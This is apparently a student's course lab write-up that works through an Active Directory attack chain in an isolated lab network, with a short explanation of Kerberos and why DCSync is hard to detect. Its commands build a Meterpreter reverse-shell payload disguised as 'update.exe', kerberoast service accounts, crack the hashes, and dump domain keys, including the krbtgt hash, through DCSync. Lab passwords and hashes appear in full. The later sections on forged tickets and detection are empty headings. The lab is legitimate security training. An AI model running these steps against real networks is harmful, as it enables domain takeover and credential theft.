[[Home]]

# Part 1 - Foundations
## Task Index

Task | Exercise | Requirement | Evidence to submit (tech journal)
-- | -- | -- | --
Task 1 | Lab Access & Tool Check | Ungraded prerequisite | Position-check output showing 88/389/445 reachable + your mesh IP
Task 2 | Kerberos in Your Own Words | Ungraded prerequisite | Your diagram of AS/TGS exchange + one sentence on what the PAC claims
Task 3 | Initial Access: Catch the Callback | Required (must complete) | Meterpreter session opened + `sysinfo`/`getuid` output
Task 4 | Recon: Find the Planted Mistake | Elective (choose 3) | Domain Admins listing showing `svc_backup` + SPN list
Task 5 | Kerberoasting: Capture the Hashes | Required (must complete) | 3 × `$krb5tgs$23$` hashes with account names annotated
Task 6 | Crack the Hashes | Required (must complete) | john/hashcat output with `0 left` + which password belongs to which SPN
Task 7 | DCSync: Extract the Domain Keys | Elective (choose 3) | The `krbtg`t and `WS08-DC$` lines from the dump, annotated
Task 8 | Golden Ticket: Forge & Use | Required (must complete) | `describeTicket` summary + the DC's C$ listing with no credentials
Task 9 | Silver Ticket: Forge & Use | Elective (choose 3) | Service Name in the forged TGS (describeTicket) + one-paragraph golden-vs-silver comparison
Task 10 | Windows-Side: Ticket Injection | Elective (choose 3) | `klist` showing the forged ticket + `golden.txt` proof on the DC
Task 11 | Post-Exploitation: The Checklist | Required (must complete) | Backdoor account in Domain Admins + the DC scheduled task, plus artifacts each step left
Task 12 | Pass-the-Hash | Elective (choose 3) | Session opened with hash-only auth + one sentence on why the hash is a password
Task 13 | Detection Write-Up | Required (must complete) | For 3 attack steps: the event ID you would hunt, and the query you would run
Task 14 | Remediation (optional extra credit) | Optional extra credit | krbtgt double-reset evidence + the golden ticket failing afterwards

## Lab Network 

Host | IP (mesh) | Role
-- | -- | --
`kali` | `192.168.77.60` | Your attacker box (Proxmox VM). impacket, Metasploit, john, hashcat, faketime. All attacker commands start here.
`ws08-win11` | `192.168.77.100` | Windows 11 client — the only Windows workstation. Initial-access target and pivot host for lateral movement.
`ws08-dc` | `192.168.77.53` | Domain Controller (Server 2025 Core): AD DS + DNS + KDC. Holds every account's keys.

## Users
Account | Password | Role in the story
-- | -- | --
`student01` | `ChamplainWaze!` | Low-privilege domain user: your legitimate starting point. Enough to kerberoast (Lesson 6).
`svc_sql` | `sunshine1!` | Service account with SPN `MSSQLSvc/ws08-sql.ws08.local:1433`. Kerberoastable.
`svc_iis` | `chocolate1!` | Service account with SPN `HTTP/intranet.ws08.local`. Kerberoastable.
`svc_backup` | `trustno1!` | Service account with SPN `HTTP/ws08-backup.ws08.local`, and is member of Domain Admins. The planted mistake that makes the whole chain work.
`WS08\Administrator` | `LabAdmin!2025` | Domain Administrator (RID 500). You will impersonate this account with forged tickets.
`Docker` (local, ws08-win11) | `admin` | Workstation local admin: the context your RAT runs in. Also the RDP login for the Windows 11 desktop.

### Lab Access
RDP from Kali into the Windows 11 client `ws08-win11` (`192.168.77.100`):

```
xfreerdp /v:192.168.77.100 /u:<user> /p:<pass> /cert:ignore
```

## Tooling 
Tool | Used for
-- | --
impacket (`GetUserSPNs`, `secretsdump`, `ticketer`, `smbclient`, `wmiexec`…) | Every Kerberos/AD interaction from Kali: roasting, DCSync, ticket forging, use of forged tickets
Rubeus + mimikatz (on ws08-win11, `C:\Tools\`) | Windows-side roasting and ticket injection (pass-the-ticket) from the foothold
john / hashcat | Offline cracking of the TGS-REP hashes (Lesson 7)
Metasploit 6 | Listener/RAT (Lesson 4) and psexec delivery with password or hash (Lesson 13)
faketime | Working around the lab's VM clock skew for Kerberos commands (see the clock-skew box in Lesson 9)

## TASK 1: Lab Access & Tool Check
### Position Checks:
Commands:
```
hostname -I
ping -c 2 -W 2 192.168.77.53
nc -z -v -w 3 192.168.77.53 88
nc -z -v -w 3 192.168.77.53 389
nc -z -v -w 3 192.168.77.53 445
```
Output:<br>
<img width="503" height="466" alt="{96646A73-985E-4EBF-ACAB-3017FAA8558C}" src="https://github.com/user-attachments/assets/b1a7bb45-ba4b-4d33-80fe-427497e93ed0" />

## Write /tmp/krb5.conf
```
cat > /tmp/krb5.conf << 'EOF'
[libdefaults]
    default_realm = WS08.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
    rdns = false
    ticket_lifetime = 24h
    forwardable = true
[realms]
    WS08.LOCAL = {
        kdc = 192.168.77.53
        admin_server = 192.168.77.53
    }
[domain_realm]
    .ws08.local = WS08.LOCAL
    ws08.local = WS08.LOCAL
EOF
```
## rdp and verify Desktop access
```
xfreerdp /v:192.168.77.100 /u:Docker /p:admin /cert:ignore
```
Remote Desktop:<br>
<img width="1024" height="748" alt="{746CDF1C-4810-4380-A039-B5E3EC34D185}" src="https://github.com/user-attachments/assets/27469fee-4b23-486d-8af6-bd06f2e15d39" />

## Understanding Kerberos
### Cast
* **Client**: you, as student01. You have a password; the domain stores its derived keys.
* **KDC (Key Distribution Center)**: runs on the Domain Controller. It is two services in one: the AS (Authentication Service, which verifies who you are) and the TGS (Ticket Granting Service, which hands out service tickets).
* **Service**: anything with an SPN: a SQL server, a web app, or the machine account of the DC itself serving files over SMB.
* **SPN (Service Principal Name)**: the mapping "this service runs as that account" (e.g. MSSQLSvc/ws08-sql… → svc_sql). Kerberos needs it to know which account's key must encrypt the service ticket.
* **krbtgt account**: the special account whose key the KDC uses to sign tickets. Nobody logs on as it. Its key is the root of trust of the entire domain: steal it and you can mint tickets the KDC will believe (Lesson 9).
* **PAC (Privilege Attribute Certificate)**: the blob inside every ticket that states who you are: user RID, group memberships, validity. Services trust it because the KDC signed it. The PAC is why a forged ticket can claim any identity: once you hold the signing key, you write your own biography.

### Three Step Dance
```
1. AS-REQ / AS-REP    prove your password            -> receive a TGT
   "may I have a visitor badge?"
   The TGT is signed with the krbtgt key. Its PAC says who you are.

2. TGS-REQ / TGS-REP  present the TGT                -> receive a SERVICE TICKET
   "badge in hand, give me a ticket for THIS one service"
   The service ticket is encrypted with the SERVICE ACCOUNT's key,
   and repeats the PAC inside.

3. AP-REQ             present the service ticket      -> you're in
   The service decrypts it with its OWN key and trusts the PAC.
```

# Part 2 - Foothold and Roast
**Goal:** execute code on the workstation that connects out to you and gives you an interactive agent.
## Initial Access: RAT
Build the payload
```
# Kali
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f exe -o update.exe
```
Start the listener
```
# Kali
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run -j'
```
Open http server:
```
# Kali
cd /tmp && python3 -m http.server 8080
```

**On the RDP**:<br>
Open browser --> `http://192.168.77.60:8080/update.exe` --> download --> run<br>

Session opened:<br>
<img width="865" height="223" alt="{7577A1E8-145E-4400-B7BB-3DBD5116EC22}" src="https://github.com/user-attachments/assets/04bcc751-6cfb-4ef3-9999-8582c4b80490" /><br>

Verification:<br>
```
meterpreter > sysinfo
meterpreter > getuid
```
Expected Output:<br>
<img width="445" height="226" alt="{B26BCA9C-F432-4174-B28B-6BE0FF84C7F3}" src="https://github.com/user-attachments/assets/dd037570-70ab-474d-8a00-7f60f17d7309" /><br>

## Kerberoasting
In the RDP, run Rubeus:
```
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
```
It should return 3 hashes. Copy those hashes into a file on Kali at `/tmp/tgs.txt`

Hash outputs:<br>
<img width="824" height="361" alt="{4F320E31-5F75-4E66-A0EE-E4B2912BB32A}" src="https://github.com/user-attachments/assets/085326d7-1242-4667-9392-2bb983b0eb53" />
## Cracking the Hashes
Making hashes readable for john:
```
grep -oP '\$krb5tgs\$.*' /tmp/tgs.txt > /tmp/hashes.txt
```
New hashes format:<br>
<img width="828" height="563" alt="{AF580B27-FA57-4CC7-9BB2-021DE4EF04C5}" src="https://github.com/user-attachments/assets/3ec8cf91-1a30-47af-8dc8-3263cfd306f0" />

Create pass.txt:
```
cat > /tmp/pass.txt << 'EOF'
sunshine1!
chocolate1!
trustno1!
EOF
```

On Kali, run john against the hash files. 
```
john --wordlist=/tmp/pass.txt --format=krb5tgs /tmp/hashes.txt
john --show --format=krb5tgs /tmp/hashes.txt
```
Cracking output:<br>
<img width="398" height="102" alt="{4102C8F1-77ED-440E-A63D-CEE8F1CF906E}" src="https://github.com/user-attachments/assets/8f924fa2-11a2-404a-b70b-266b77fbbd6e" /><br>

Password Map:<br>
Account | SPN | Password
-- | -- | --
svc_sql | MSSQLSvc/ws08-sql.ws08.local:1433 | sunshine1!
svc_iis | HTTP/intranet.ws08.local | chocolate1!
svc_backup | HTTP/ws08-backup.ws08.local | trustno1!

# Part 3 - Forged Tickets
## DCSync: Domain Keys
Make sure your meterpreter session is still open:
```
sessions
```
<img width="784" height="142" alt="{1705021E-8CE9-446E-A8A4-4FBD1B2E9590}" src="https://github.com/user-attachments/assets/af580cf6-2c8d-4ff5-a4dc-124107720599" /><br>

Set up the route:
```
sessions -i 1
run autoroute -s 192.168.77.0/24
```
<img width="549" height="139" alt="{9CD69A23-032F-44C3-85A2-984172F6BC61}" src="https://github.com/user-attachments/assets/efbbc192-0c9d-47ca-a008-f62e4d4aee97" /><br>

Run secretdump from another Kali terminal:
```
impacket-secretsdump 'ws08.local/svc_backup:trustno1!@192.168.77.53' | tee /tmp/dump.txt
```
<img width="837" height="638" alt="{1FC99243-2558-47F7-91E2-82FA2F470749}" src="https://github.com/user-attachments/assets/01934021-0a02-4324-b732-51d948383900" /><br>

Isolate key lines:
```
grep -E '^krbtgt|^WS08-DC\$|^svc_backup' /tmp/dump.txt
```
<img width="811" height="270" alt="{5FAF8F4A-E41D-4948-8968-562DB2A0562E}" src="https://github.com/user-attachments/assets/7a3d7e6f-46c9-48ab-a9d8-cab9e8777802" /><br>
Annotated key lines:
```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:194b9b8917e7cbf0cd8dbbaeafd99d5c:::
└─ RID 502 = krbtgt account. The NT hash (194b9b89...) is the RC4 krbtgt key.
   This signs all TGTs in the domain → enables Golden Ticket forgery

krbtgt:aes256-cts-hmac-sha1-96:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
└─ AES256 form of the krbtgt key. Required for this KDC (RC4 golden tickets rejected).

svc_backup:1107:...:8d7d16aaca4ce189e04f3155e704fafe:::
└─ NT hash of svc_backup (Domain Admin). 

WS08-DC$:1001:...:14a4790a090a21e905b4cd11967b84dd:::
└─ DC machine account NT hash. Used to forge Silver Tickets (Task 9)
   for services running as the DC machine account (e.g. cifs/ws08-dc.ws08.local).

WS08-DC$:aes256-cts-hmac-sha1-96:6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7
└─ AES256 form of the DC machine key. Needed for Silver Ticket forgery on this KDC.
```
### Why is DCSync traffic hard to detect?
DCSync is difficult to detect because it abuses a legitimate Active Directory feature rather than exploiting a vulnerability. The MS-DRSR (Directory Replication Service Remote Protocol) is the same protocol domain controllers use to replicate directory changes between each other. When `impacket-secretsdump` runs as `svc_backup`, it sends a valid replication request over the network. No code executes on the DC, no files are written, no services are installed. To a network monitor, the traffic looks identical to routine DC synchronization. The only anomaly is that the source of the replication request is a workstation, not a domain controller. Without specific monitoring for Event ID 4662, this attack is effectively invisible.

## Golden Ticket
## Silver Ticket
## Windows-Side Ticket Ops

# Part 4 - Post-Ex & Defense
## Post Exploitation
## psexec & Pass-The-Hash
## The Full Attack Chain
## Detection: Blue Team View